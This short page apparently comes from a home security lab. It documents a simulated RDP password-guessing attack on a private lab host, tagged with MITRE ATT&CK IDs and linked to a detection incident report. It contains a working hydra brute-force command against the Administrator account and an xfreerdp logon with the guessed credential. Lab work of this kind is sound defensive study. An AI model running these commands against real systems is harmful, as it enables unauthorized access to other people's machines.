# ⚔️ Attack Simulation 02: RDP Password Guessing (Successful Logon)

**MITRE ATT&CK:** T1110.001 → T1078 → T1021.001

**Attack:**
```bash
hydra -l Administrator -P pass.txt rdp://192.168.56.20 -V
```
Hydra found a valid password for `Administrator` after several attempts.

![Hydra successful password found](../docs/02-hydra-success.png)

**Login with the discovered credential:**
```bash
xfreerdp /u:Administrator /p:'<password>' /v:192.168.56.20
```

![RDP session established](../docs/02-xfreerdp-session.png)

**Result:** Interactive RDP session established on the `Administrator` account at 01:03:59 (UTC+8). The session disconnected and reconnected 4 times over the next ~10 seconds.

**Detection:** see [Incident Report 02](../incident-reports/02-rdp-password-guessing-successful-logon.md).
